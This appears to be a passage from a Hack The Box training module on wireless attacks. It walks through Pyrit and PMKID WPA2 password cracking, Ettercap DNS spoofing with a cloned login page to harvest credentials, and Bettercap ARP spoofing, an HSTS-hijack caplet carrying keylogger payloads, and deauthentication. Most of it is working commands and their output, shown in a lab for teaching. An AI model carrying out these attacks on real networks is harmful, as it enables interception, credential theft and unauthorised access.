  --aes            : Use AES

Recognized commands:
  analyze                 : Analyze a packet-capture file
  attack_batch            : Attack a handshake with PMKs/passwords from the db
  attack_cowpatty         : Attack a handshake with PMKs from a cowpatty-file
  attack_db               : Attack a handshake with PMKs from the db
  attack_passthrough      : Attack a handshake with passwords from a file
  batch                   : Batchprocess the database
  benchmark               : Determine performance of available cores
  benchmark_long          : Longer and more accurate version of benchmark (5 minutes)
  check_db                : Check the database for errors
  create_essid            : Create a new ESSID
  delete_essid            : Delete a ESSID from the database
  eval                    : Count the available passwords and matching results
  export_cowpatty         : Export results to a new cowpatty file
  export_hashdb           : Export results to an airolib database
  export_passwords        : Export passwords to a file
  help                    : Print general help
  import_passwords        : Import passwords from a file-like source
  import_unique_passwords : Import unique passwords from a file-like source
  list_cores              : List available cores
  list_essids             : List all ESSIDs but don't count matching results
  passthrough             : Compute PMKs and write results to a file
  relay                   : Relay a storage-url via RPC
  selftest                : Test hardware to ensure it computes correct results
  serve                   : Serve local hardware to other Pyrit clients
  strip                   : Strip packet-capture files to the relevant packets
  stripLive               : Capture relevant packets from a live capture-source
  verify                  : Verify 10% of the results by recomputation
```

---

## Evaluating CPU Performance

We begin by running the `list_cores` command to enumerate available cores.

```shell
pyrit list_cores

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

The following cores seem available...
#1:  'CPU-Core (SSE2/AES)'
#2:  'CPU-Core (SSE2/AES)'
#3:  'CPU-Core (SSE2/AES)'
#4:  'CPU-Core (SSE2/AES)'
```

The output reports four CPU cores, which helps gauge how quickly a brute-force run can proceed. 

Next, we can run the tool's `benchmark` command to measure the performance of the available CPU cores. 

```shell
pyrit benchmark

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Running benchmark (6231.7 PMKs/s)... \ 

Computed 6231.74 PMKs/s total.
#1: 'CPU-Core (SSE2/AES)': 1650.8 PMKs/s (RTT 3.0)
#2: 'CPU-Core (SSE2/AES)': 1654.6 PMKs/s (RTT 2.9)
#3: 'CPU-Core (SSE2/AES)': 1645.6 PMKs/s (RTT 3.0)
#4: 'CPU-Core (SSE2/AES)': 1653.4 PMKs/s (RTT 2.9)
```

This benchmark provides an estimate of how many password attempts per second each core (and the system as a whole) can perform.

---

## Capturing the Handshake

The cracking process starts by capturing a WPA handshake from the target network. Once the handshake is collected, we use the `strip` command to filter the capture file and isolate relevant packets. The `-o` flag writes the filtered output to a new file.

```shell
pyrit -r capture.pcap -o handshakes.pcap strip

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Parsing file 'HTB-01.cap' (1/1)...
Parsed 12 packets (12 802.11-packets), got 2 AP(s)

#1: AccessPoint d8:d6:3d:eb:29:d5 ('HTB')
#2: AccessPoint 9c:9a:03:39:bd:7a ('HackTheBox-WCD')
  #0: Station 6a:e5:5d:26:1f:38, 1 handshake(s)
    #1: HMAC_SHA1_AES, good*, spread 1

New pcap-file 'handshakes.pcap' written (7 out of 12 packets)
```

The output shows how many packets were parsed and which access points were found. We can then analyze the new capture file using the `analyze` command.

```shell
pyrit -r handshakes.pcap analyze

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Parsing file 'handshakes.pcap' (1/1)...
Parsed 7 packets (7 802.11-packets), got 2 AP(s)

#1: AccessPoint d8:d6:3d:eb:29:d5 ('HTB'):
#2: AccessPoint 9c:9a:03:39:bd:7a ('HackTheBox-WCD'):
  #1: Station 6a:e5:5d:26:1f:38, 1 handshake(s):
    #1: HMAC_SHA1_AES, good*, spread 1
```

There are two ways to perform offline password cracking with Pyrit:

1. `Direct Bruteforce`
2. `Precomputed PMKs`

## 1. Direct Bruteforce 

To perform the direct bruteforce attack using Pyrit, the `attack_passthrough` option can be used along with the `-e` option to specify the SSID and the `-i` option to provide the wordlist.

```shell
pyrit -r handshakes.pcap -e 'HackTheBox-WCD' -i /opt/wordlist.txt attack_passthrough

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Parsing file 'handshakes.pcap' (1/1)...
Parsed 7 packets (7 802.11-packets), got 2 AP(s)

Picked AccessPoint 9c:9a:03:39:bd:7a automatically...
Tried 80004 PMKs so far; 1184 PMKs per second.

The password is '<SNIP>'.
```

The process attempts each password from the wordlist, checking it against the handshake. The correct password is displayed once found.

## 2. Precomputed PMKs

To precompute the Pairwise Master Keys, we start by adding the target SSID using `create_essid`. 

```shell
pyrit -e 'HackTheBox-WCD' create_essid

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Connecting to storage at 'file://'...  connected.
Created ESSID 'HackTheBox-WCD'
```

Then, we load passwords from a wordlist using `import_passwords`

```shell
pyrit -i /opt/wordlist.txt import_passwords

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Connecting to storage at 'file://'...  connected.
14344393 lines read. Flushing buffers.... . 
All done.
```

Finally, we execute `batch` to process the combinations.

```shell
pyrit batch

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Connecting to storage at 'file://'...  connected.
Working on ESSID 'HackTheBox-WCD'
Processed all workunits for ESSID 'HackTheBox-WCD'; 5572 PMKs per second.

Batchprocessing done.
```

Once the database is built, we run the `attack_db` command, specifying the SSID and handshake file.

```shell
pyrit -r HTB-01.cap -e 'HackTheBox-WCD' attack_db

Pyrit 0.5.0 (C) 2008-2011 Lukas Lueg - 2015 John Mora
https://github.com/JPaulMora/Pyrit
This code is distributed under the GNU General Public License v3+

Connecting to storage at 'file://'...  connected.
Parsing file 'HTB-01.cap' (1/1)...
Parsed 14 packets (14 802.11-packets), got 2 AP(s)

Picked AccessPoint 9c:9a:03:39:bd:7a automatically...
Attacking handshake with Station 4a:42:b1:09:02:5b...
Tried 3191435 PMKs so far (74.6%); 2999356 PMKs per second..

The password is '<SNIP>'.
```

From the output, we can see that the standard brute-force method produced around `1,184 PMKs/sec`, while the precomputed database method achieved `2,999,356 PMKs/sec`. This increase occurs because Pyrit reuses PMKs that were already calculated during batch processing.

---


# Pmkidcracker

---

[Pmkidcracker](https://github.com/n0mi1k/pmkidcracker) is a lightweight Python-based tool used to recover the pre-shared key of a WPA2-protected WiFi network by exploiting a vulnerability in how some access points handle the `PMKID (Pairwise Master Key Identifier)`. Unlike traditional WPA-PSK cracking techniques that rely on capturing the 4-way handshake (often via a deauthentication attack), this method works without needing any clients to be connected. 

The attack leverages the fact that some routers will include the PMKID in the first EAPOL message (`Message 1` of `4` in the handshake) when a device tries to connect, even if the password is incorrect. This allows an attacker to:

1. `Trigger the handshake using an invalid password`
2. `Capture the PMKID if the AP is vulnerable`
3. `Perform an offline dictionary attack (using a tool such as pmkidcracker)`

Since the handshake can be triggered in managed mode, this technique is best used in environments where active attacks like deauthentication could raise alarms.

---

## Preparing the Attack

To perform this attack, we'll need the following tools:

| **Tool** | **Purpose** |
| --- | --- |
| [`capture_pmkid.py`](https://raw.githubusercontent.com/ZeroDayArcade/capture-pmkid-wpa-wifi-hacking/refs/heads/main/capture_pmkid.py) | Extracts the PMKID from a vulnerable access point |
| [`pmkidcracker.py`](https://raw.githubusercontent.com/n0mi1k/pmkidcracker/refs/heads/main/pmkidcracker.py) | Cracks the captured PMKID hash offline |


We start by cloning or downloading the `capture_pmkid.py` script. 

```shell
wget -q https://raw.githubusercontent.com/ZeroDayArcade/capture-pmkid-wpa-wifi-hacking/refs/heads/main/capture_pmkid.py
```

Then, we adjust the script to ensure that it pulls the right client MAC.

```shell
sudo sed -i 's|mac_cl = eapol_frame\[4:10\]\.hex\(\)|mac_cl = frame_body[0:6].hex|g' /opt/capture-pmkid-wpa-wifi-hacking/capture_pmkid.py
```

Finally, we run it while specifying the name of our wireless network interface and the SSID of the target network.

```shell
sudo python3 /opt/capture-pmkid-wpa-wifi-hacking/capture_pmkid.py wlan0 "HTB"

Connect to "HTB" using wlan0 and a random password to capture PMKID...
```

## 1. Triggering the Handshake

As instructed from the above output, we connect to the AP using an `incorrect` password to trigger the handshake.

![Wi-Fi authentication prompt for network "HTB," showing password entry with "Show password" checked and buttons for Cancel and Connect.](images/module-298-076.png)

---

## 2. Capturing the PMKID

After the connection attempt, `capture_pmkid.py` will extract the handshake details, including the PMKID.

```shell
<SNIP>
Connect to "HTB" using wlan0 and a random password to capture PMKID...

1st EAPoL Frame:   
b'\xb4\xd6]...'

Possible PMKID:         c4f06dfec0c42c0c62466e2291b2b7fc  
SSID:                   HTB  
MAC AP:                 d8d63deb29d5  
MAC Client:             96eeb4d65dcc  

Hashcat hc22000 format hash line:  
WPA*01*c4f06dfec0c42c0c62466e2291b2b7fc*d8d63deb29d5*d8d63deb29d5*485442***
```

The output provides a hash line in Hashcat's `22000` format, which is typically cracked using Hashcat. However, in this section we will use the alternate tool Pmkidcracker.

---

## 3. Cracking the PMKID

Now that we've extracted the PMKID and collected the required values (SSID, AP MAC, and client MAC), we can begin our cracking attempt. But first, let's quickly inspect the help menu and options available for `pmkidcracker.py`.

```shell
python3 /opt/pmkidcracker/pmkidcracker.py -h

         ___  __  __  _  __ ___  ___    ___    By n0mi1k    _             
        | _ \|  \/  || |/ /|_ _||   \  / __| _ _  __ _  __ | |__ ___  _ _ 
        |  _/| |\/| || ' <  | | | |) || (__ | '_|/ _` |/ _|| / // -_)| '_|
        |_|  |_|  |_||_|\_\|___||___/  \___||_|  \__,_|\__||_\_\\___||_| v1.0

usage: pmkidcracker.py [-h] -s SSID -ap ACCESSPOINT -c CLIENTMAC -p PMKID -w WORDLIST [-t THREADS]

options:
  -h, --help            show this help message and exit
  -s SSID, --ssid SSID  SSID of Target AP
  -ap ACCESSPOINT, --accesspoint ACCESSPOINT
                        BSSID of AP (hex)
  -c CLIENTMAC, --clientmac CLIENTMAC
                        Client MAC Address, the initiator (hex)
  -p PMKID, --pmkid PMKID
                        EAPOL Message 1 PMKID (hex)
  -w WORDLIST, --wordlist WORDLIST
                        Dictionary wordlist to use
  -t THREADS, --threads THREADS
                        Number of threads (Default=10)
```

Based on the output above, we can expect to use the following command-line flags:

| **Option** | **Description** |
| --- | --- |
| `-s` | Target network SSID |
| `-ap` | AP (access point) MAC address |
| `-c` | Client MAC address (the client that attempted to connect) |
| `-p` | Captured PMKID value |
| `-w` | Path to the password wordlist |
| `-t` | Number of threads (optional). Increase to speed up cracking |

Next, we execute the command with the previously specified arguments to commence the cracking attempt. 

```shell
python3 /opt/pmkidcracker/pmkidcracker.py -s "HTB" -ap "d8d63deb29d5" -c "96eeb4d65dcc" -p "c4f06dfec0c42c0c62466e2291b2b7fc" -w "/opt/wordlist.txt" -t 50

[*] Initializing PMKID Cracker  
[*] SSID: HTB  
[*] BSSID: d8d63deb29d5  
[*] Client Mac: 96eeb4d65dcc  
[*] PMKID: c4f06dfec0c42c0c62466e2291b2b7fc  
[*] Using Wordlist: /opt/wordlist.txt  
[*] Using Threads: 50
```

After a short time (depending on the size of the wordlist), the correct key will be displayed if it's found:

```shell
<SNIP>
[*] Initializing PMKID Cracker  
[*] SSID: HTB  
[*] BSSID: d8d63deb29d5  
[*] Client Mac: 96eeb4d65dcc  
[*] PMKID: c4f06dfec0c42c0c62466e2291b2b7fc  
[*] Using Wordlist: /opt/wordlist.txt  
[*] Using Threads: 50  

[+] CRACKED WPA2 KEY: <SNIP>  
[+] Finished in 11.49 second(s)
```

## Moving On

The PMKID attack is a stealthy to crack WPA2 passwords, as it requires no connected clients, no deauths, and no monitor mode. Tools like `capture_pmkid.py` automate the PMKID capture, while `pmkidcracker.py` allows for stealthy offline cracking using any wordlist. This combination is ideal for situations where traditional WPA attacks are too noisy or impractical.

If you need a refresher on how PMKIDs work or how they differ from standard WPA cracking, check out the `PMKID Attacks` section in the [Attacking WPA/WPA2 Wi-Fi Networks](https://academy.hackthebox.com/module/282/section/3170) module.

---


# Ettercap

---

[Ettercap](https://www.ettercap-project.org/) is an open-source network security tool commonly used to perform man-in-the-middle (MITM) attacks within local networks. It can intercept and alter network traffic between hosts and supports multiple attack techniques including ARP poisoning, DNS spoofing, DHCP spoofing, and SSL stripping. Thanks to its intuitive graphical interface and flexible plugin system, Ettercap remains a practical choice for both instructional labs and real-world security assessments.

In this section we will focus on `DNS spoofing`, since session hijacking and credential capture with ARP spoofing were already covered in the [Bypassing Wi-Fi Captive Portals](https://academy.hackthebox.com/module/details/299) module.

---

## DNS Spoofing Overview

DNS spoofing, sometimes called DNS cache poisoning, is an attack in which an adversary inserts fraudulent DNS records into a resolver's cache. When a victim queries a hostname, the resolver returns the attacker's forged IP address instead of the legitimate one. This redirect allows the attacker to serve fake websites under the guise of a trusted service. Typically, attackers will spoof high‑value targets such as banking portals, government sites, login pages, captive portals, and SaaS applications. 

DNS spoofing generally falls into two categories:

1. `Internet DNS Spoofing` - This involves manipulating public DNS infrastructure by corrupting the cache of external resolvers. A well‑known example [occurred in 2015](https://www.domain-b.com/infotech/it-news/google-lenovo-hit-by-dns-attack) when attackers compromised DNS servers responsible for Google's Vietnam domain, redirecting visitors to a defaced website. Another case took place in [Brazil in 2017](https://securelist.com/massive-dns-poisoning-attacks-in-brazil/31628/) when attackers altered DNS entries for major banks, diverting customers to near‑identical phishing pages that harvested credentials and installed malware. These incidents show how damaging poisoned DNS records can be on a national scale.

2. `Intranet DNS Spoofing` - This occurs inside a local network where an attacker intercepts or forges DNS responses to mislead internal users. For example, someone on the same Wi‑Fi can use Ettercap to spoof DNS replies and redirect employees who attempt to access internal resources, such as payroll or HR portals, to credential‑harvesting pages. This approach frequently relies on ARP spoofing to place the attacker in the traffic path and bypass local network defenses.

---

## DNS Spoofing in Action

To illustrate the flow of this attack, consider a typical public Wi‑Fi scenario. You join an open network at a coffee shop. An attacker on the same network launches DNS spoofing by intercepting DNS queries with Ettercap or by replying to them through a rogue DNS service. When your device asks for the IP address of a website, the attacker provides a forged response and silently redirects you to a malicious page designed to imitate the real one. From your perspective, everything appears normal, but the attacker now controls the destination.

#### Lab Scenario 
In our lab, the target is the HTB Dev Forum, a private portal for Hack The Box developers. Once an attacker connects to the same public Wi‑Fi, their objective becomes clear: `redirect a logged‑in HTB employee to a spoofed copy of the forum and obtain their credentials`.

We will walk through how this unfolds and how Ettercap enables the attack.

![Hack The Box Dev Forum login page with username and password fields and a "Sign In" button.](images/module-298-078.png)

Our first step is to connect to the open Wi-Fi network named `CoffeeHouse`. This places us on the same subnet as the target device, allowing us to observe and manipulate local traffic.

![Wi-Fi menu showing connected network "CoffeeHouse" with option to disconnect.](images/module-298-077.png)

After connecting, we confirm the IP address assigned to our interface.

```shell
ifconfig wlan0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 200.200.200.62  netmask 255.255.255.0  broadcast 200.200.200.255
        inet6 fe80::ccd4:73db:2207:f17b  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 13  bytes 2882 (2.8 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 32  bytes 5707 (5.7 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Next, we modify the DNS spoofing rules by editing `/etc/ettercap/etter.dns`. Here, we define which domain should be redirected and where it should point. In our example, we spoof the domain `htbforum-dev.com` to resolve to our local attack box. For broader redirection, the wildcard `*` can be used to hijack all DNS queries.

![Terminal showing ettercap DNS config notes and an entry mapping htbforum-dev.com to IP 200.200.200.62.](images/module-298-081.png)

Ettercap needs elevated privileges to perform raw packet manipulation. We adjust the `ec_uid` and `ec_gid` values in `/etc/ettercap/etter.conf`, setting both to `0` so Ettercap runs as root.

![Ettercap configuration file in nano editor, showing copyright, GPL license, and privilege settings ec_uid = 0, ec_gid = 0.](images/module-298-080.png)

We also enable the built-in `iptables` redirection rules by uncommenting the appropriate section in the same config file. This allows incoming DNS requests to be transparently redirected to our machine.

![Terminal showing ettercap config lines for "redir" commands using iptables to redirect network traffic.](images/module-298-079.png)

Next, we enable IP forwarding. This ensures that the intercepted traffic is forwarded properly to its destination, maintaining connectivity for the victim while our spoofed responses are injected.

```shell
sudo sysctl -w net.ipv4.ip_forward=1

net.ipv4.ip_forward = 1
```

With configuration complete, we launch the Ettercap graphical interface and select `wlan0` as our interface.

![Ettercap setup screen with a spider-router logo, options for sniffing at startup (enabled), primary interface set to wlan0, and bridged sniffing disabled.](images/module-298-085.png) 

Before we begin, we stop any active sniffing sessions by clicking the play/pause button in the top-left corner. Then, we initiate host discovery using the magnifying glass icon.

![Ettercap main screen with large spider-router logo, toolbar buttons for starting/stopping sniffing, scanning hosts, host list, MiTM menu, stop MiTM, Ettercap menu, and a log panel at the bottom. Red text labels indicate each button’s function.](images/module-298-084.png)

Once the scan is complete, we click the adjacent icon to list discovered hosts. Since we don't know which device belongs to the HTB employee, we add all detected hosts to `Target 1`.

![Ettercap host list showing two IP and MAC address pairs, with one host selected and added to Target 1.](images/module-298-083.png)

Next, we open the plugin menu (hamburger icon) and double-click `dns_spoof` to activate it.

![Ettercap plugins tab showing: arp_cop, autoadd, chk_poison, dns_spoof, and dos_attack, with short descriptions.](images/module-298-082.png)

At this stage, we also start the Apache web server with a cloned copy of the HTB Dev Forum already prepared in `/var/www/html`.

```shell
sudo systemctl enable apache2
sudo systemctl start apache2
```

Finally, we use the MITM menu to select `ARP poisoning`.

![Ettercap plugins tab with MITM menu open, highlighting "ARP poisoning" option.](images/module-298-088.png)

Ettercap begins intercepting and spoofing DNS responses. Now we wait for a victim to attempt to log in to the real portal.

![Ettercap plugins list with arp_cop, autoadd, chk_poison, dns_spoof, and dos_attack; log shows DNS spoofing for htbforum-dev.com to 200.200.200.62.](images/module-298-087.png)

Once the target loads the spoofed page and enters their credentials, we capture them in plain text.

![Ettercap log showing DHCP DISCOVER messages and captured HTTP POST credentials (username and password) for htbforum-dev.com.](images/module-298-086.png)

---


# Bettercap

---

[Bettercap](https://www.bettercap.org/) builds on the core ideas of Ettercap but pushes them further, offering a modern framework with a new scripting engine. It supports traditional MITM techniques (e.g., ARP poisoning, DNS spoofing, SSL stripping) while expanding into niche areas like Bluetooth Low Energy (BLE) exploitation and HID injection. One of Bettercap's key additions is the use of [caplets](https://www.bettercap.org/usage/interactive_session/#caplets), which are small scripts for automating the workflow of an interactive session.

In this section section, we'll walk through three common scenarios with Bettercap:

- `ARP Spoofing`  
- `WPA2 4-Way Handshake Capture`  
- `PMKID (Clientless WPA2) Attack`  

---

## 1. ARP Spoofing Attack

`ARP (Address Resolution Protocol) spoofing` is a common man-in-the-middle (MITM) technique used to intercept traffic on local networks. By sending forged ARP responses, an attacker can trick other hosts into associating their MAC address with the IP of the gateway or another trusted device. Once the victim's ARP cache has been poisoned, traffic intended for the trusted device is unknowingly sent to the attacker. The attacker can then monitor, modify, or redirect the incoming traffic in real time. 

![Normal network: system communicates directly with router. ARP spoof attack: attacker’s device pretends to be both router and system, intercepting communication between them.](images/module-298-089.png)

Since ARP Spoofing is used to obtain the MITM position, we can think of it as precursor for other malicious actions such as:

- `Capturing plaintext credentials`
- `Redirecting victims to fake websites (DNS spoofing)`
- `Downgrading SSL connections`
- `Injecting malicious content into web traffic`

Previously, we covered these techniques with Ettercap in the [Bypassing Wi-Fi Captive Portals](https://academy.hackthebox.com/module/299/section/3487) module. Now we’ll try them using Bettercap.

First, ensure that you're connected to the target Wi-Fi network.

```shell
ifconfig wlan0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 200.200.200.62  netmask 255.255.255.0  broadcast 200.200.200.255
        inet6 fe80::e6ca:1244:a787:afac  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 8  bytes 1256 (1.2 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 28  bytes 4664 (4.6 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Then, we can launch Bettercap.  We'll specify `wlan0` as the network interface since it's currently associated with the access point.

```shell
sudo bettercap -iface wlan0

bettercap v2.41.4 (built for linux amd64 with go1.24.6) [type 'help' for a list of commands]

200.200.200.0/24 > 200.200.200.62  » 
```

Once the interactive prompt appears, Bettercap will begin to actively monitor the network (though it has yet begin any discovery or manipulation). 

To start learning about the environment, we'll use the [net.probe](https://www.bettercap.org/modules/ethernet/netprobe/) module.

```shell
200.200.200.0/24 > 200.200.200.62  » net.probe on
```

After a few moments, all reachable clients on the network will have been discovered. We can display the results using `net.show`.

```shell
200.200.200.0/24 > 200.200.200.62  » net.show

┌────────────────┬───────────────────┬────────────────────┬────────┬───────┬───────┬──────────┐
│      IP ▴      │        MAC        │        Name        │ Vendor │ Sent  │ Recvd │   Seen   │
├────────────────┼───────────────────┼────────────────────┼────────┼───────┼───────┼──────────┤
│ 200.200.200.62 │ 02:00:00:00:01:00 │ wlan0              │        │ 0 B   │ 0 B   │ 20:07:48 │
│                │                   │                    │        │       │       │          │
│ 200.200.200.1  │ 52:cd:8c:79:ad:87 │ captive.htb.local. │        │ 120 B │ 92 B  │ 20:07:54 │
│ 200.200.200.58 │ 02:00:00:00:05:00 │                    │        │ 120 B │ 92 B  │ 20:07:54 │
│ 200.200.200.59 │ 02:00:00:00:04:00 │                    │        │ 120 B │ 92 B  │ 20:07:54 │
│ 200.200.200.60 │ 02:00:00:00:03:00 │                    │        │ 120 B │ 92 B  │ 20:07:54 │
└────────────────┴───────────────────┴────────────────────┴────────┴───────┴───────┴──────────┘

↑ 13 kB / ↓ 33 kB / 761 pkts

```

From this output, we can see several client devices (`.58`, `.59`, and `.60`) as well as the gateway (`.1`). In this example we will target `200.200.200.60`, although we could substitute any other host on the subnet.

Before we begin ARP spoofing, let's pause for a moment and examine a few things from the `victim's perspective`. While we are performing this attack from the attacker's machine (`.62`), the next couple of commands show what the `victim device` sees before the spoofing begins. These are for demonstration; you won't be able to run them in the attack VM, but they give valuable context.

Below is the ARP table of the victim. At this point, everything is functioning normally. 

```shell
root@Client:~# arp -a

captive.htb.local (200.200.200.1) at 52:cd:8c:79:ad:87 [ether] on wlan0
```

The gateway `200.200.200.1` is correctly mapped to its actual MAC address.

Now, let's shift back to our `attack host` and begin the ARP spoofing attack. We'll target both the gateway (`.1`) and the victim (`.60`) so that both ends of the communication are poisoned.

```shell
200.200.200.0/24 > 200.200.200.62  » set arp.spoof.targets 200.200.200.1,200.200.200.60
200.200.200.0/24 > 200.200.200.62  » arp.spoof on
```

To confirm that the attack is working, we will again look at the `victim's ARP cache`.

```shell
root@Client:~# arp -a

WiFiTools (200.200.200.62) at 02:00:00:00:01:00 [ether] on wlan0
captive.htb.local (200.200.200.1) at 02:00:00:00:01:00 [ether] on wlan0
```

Now the victim sees the MAC address of our attack host tied to the IP of the gateway. This confirms that our attack succeeded, as we have inserted ourselves into the communication path. Subsequently, we can begin intercepting and manipulating traffic. 

For instance, to view HTTP credentials in plaintext, we can use Bettercap's [HTTP proxy](https://www.bettercap.org/modules/ethernet/proxies/httpproxy/).

```shell
200.200.200.0/24 > 200.200.200.62  » http.proxy on
```

Captured credentials will appear directly in the console. However, for HTTPS traffic, we need to use a caplet. 

 ---
 
## Caplets

Caplets are small Bettercap scripts that set variables, enable modules, and automate attack workflows. You can view available caplets by running `caplet.show`.

```shell
200.200.200.0/24 > 200.200.200.62  » caplets.show

┌─────────────────────────────────────┬────────────────────────────────────────────────────────────────────────────┬────────┐
│                Name                 │                                    Path                                    │  Size  │
├─────────────────────────────────────┼────────────────────────────────────────────────────────────────────────────┼────────┤
│ crypto-miner/crypto-miner           │ /usr/local/share/bettercap/caplets/crypto-miner/crypto-miner.cap           │ 666 B  │
| ...SNIP...                          |                                                                            |        |
│ hstshijack/hstshijack               │ /usr/local/share/bettercap/caplets/hstshijack/hstshijack.cap               │ 1.6 kB │
│ http-req-dump/http-req-dump         │ /usr/local/share/bettercap/caplets/http-req-dump/http-req-dump.cap         │ 591 B  │
```

Let's look inside the `hstshijack` caplet. In this case, `hstshijack` replaces real domains with lookalike versions (for example, `google.com` → `google.corn`) and redirects the victim’s traffic to Bettercap instead of the legitimate site.

```shell
sudo cat /usr/local/share/bettercap/caplets/hstshijack/hstshijack.cap

# Documentation can be found at https://github.com/bettercap/caplets/tree/master/hstshijack

# Domains assigned to 'hstshijack.targets', 'hstshijack.blockscripts' and 'hstshijack.payloads'
# variables get precendence over those assigned to the 'hstshijack.ignore' variable.
set hstshijack.targets         google.com, *.google.com, gstatic.com, *.gstatic.com
set hstshijack.replacements    google.corn,*.google.corn,gstatic.corn,*.gstatic.corn
set hstshijack.ssl.domains     /usr/local/share/bettercap/caplets/hstshijack/domains.txt
set hstshijack.ssl.index       /usr/local/share/bettercap/caplets/hstshijack/index.json
set hstshijack.ssl.check       true
#set hstshijack.blockscripts    example.com,*.example.com
set hstshijack.obfuscate       true
set hstshijack.payloads        *:/usr/local/share/bettercap/caplets/hstshijack/payloads/hijack.js,*:/usr/local/share/bettercap/caplets/hstshijack/payloads/sslstrip.js,*:/usr/local/share/bettercap/caplets/hstshijack/payloads/keylogger.js,*.google.com:/usr/local/share/bettercap/caplets/hstshijack/payloads/google-search.js,google.com:/usr/local/share/bettercap/caplets/hstshijack/payloads/google-search.js
set hstshijack.whitelist       /usr/local/share/bettercap/caplets/hstshijack/whitelist.json
set hstshijack.ignore          captive.apple.com,connectivitycheck.gstatic.com,detectportal.firefox.com,www.msftconnecttest.com

net.recon on

set http.proxy.script  /usr/local/share/bettercap/caplets/hstshijack/hstshijack.js
http.proxy on

set dns.spoof.domains  google.corn,*.google.corn,gstatic.corn,*.gstatic.corn
set dns.spoof.all      true
dns.spoof on
```

Near the top of the caplet, a link to the caplet's [documentation](https://github.com/bettercap/caplets/tree/master/hstshijack) is provided.

In the body of the caplet, we can see the commands and modules that it executes. The rest of the script defines the domains to spoof, specifies replacement values, loads JavaScript payloads, enables SSL stripping, and configures Bettercap's DNS and HTTP proxy modules. Together, these settings automate the entire hijacking workflow.

---

## 2. Cracking the 4-Way Handshake (Deauthentication Attack)

A `deauthentication attack` targets a weakness in the WiFi protocol by sending deauthentication packets to clients, forcing them to disconnect from an access point (AP). Since these frames are typically unencrypted, most networks are vulnerable unless specific protections (like [802.11w](https://en.wikipedia.org/wiki/IEEE_802.11w-2009)) are in place.

We've seen this attack several times already, particularly with the automated attack tools discussed earlier. The basic idea is to disconnect a client, wait for them to re-associate with the AP, and capture the handshake in the process. We can later attempt to crack it offline.

Let's walk through how to carry this out using Bettercap. Make sure your wireless interface is already in `monitor mode`.

```shell
iwconfig wlan0mon

wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.457 GHz  Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:on
```

Now, we are ready to start Bettercap.

```shell
bettercap -iface wlan0mon

bettercap v2.32.0 (built for linux amd64 with go1.18.1) [type 'help' for a list of commands]
```

Just as we did for the previous attack, we'll select the `wifi.recon` module to discover nearby access points and clients.

```shell
 wlan0mon  » wifi.recon on
[10:35:57] [sys.log] [inf] wifi using interface wlan0mon (02:00:00:00:01:00)
[10:35:57] [sys.log] [war] wifi could not set interface wlan0mon txpower to 30, 'Set Tx Power' requests not supported
[10:35:57] [sys.log] [war] wifi error while activating handle: error while setting interface wlan0mon in monitor mode: Cannot set rfmon for this handle, interface might already be monitoring. retrying!
[10:35:57] [sys.log] [inf] wifi started (min rssi: -200 dBm)
 wlan0mon  » [10:35:57] [sys.log] [inf] wifi channel hopper started.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-Guest (-30 dBm) detected as 9c:9c:03:33:bd:7a.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-DEV (-30 dBm) detected as 9c:9a:03:40:bd:7a.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-Cargo (-30 dBm) detected as d8:d6:3d:ab:39:d1.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-Port (-30 dBm) detected as d8:d7:3d:eb:39:d1.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-Internal (-30 dBm) detected as d8:d6:4d:eb:39:d1.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-Router (-30 dBm) detected as bc:90:ed:44:7c:b2.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-Secure (-30 dBm) detected as 9c:9b:04:39:bd:7a.
 wlan0mon  » [10:35:58] [wifi.ap.new] wifi access point Inlane-Corp (-30 dBm) detected as 52:cd:8c:79:ad:14.
 wlan0mon  » [10:36:00] [wifi.ap.new] wifi access point Inlane-Archieve (-30 dBm) detected as 54:a0:50:75:d2:40 (ASUSTek COMPUTER INC.).
```

Let's allow it run for a few minutes to gather sufficient data. Then, we'll list discovered access points.

```shell
wlan0mon  » wifi.show

┌─────────┬───────────────────┬─────────────────┬──────────────────┬─────┬────┬─────────┬───────┬───────┬──────────┐
│ RSSI ▴  │       BSSID       │      SSID       │    Encryption    │ WPS │ Ch │ Clients │ Sent  │ Recvd │   Seen   │
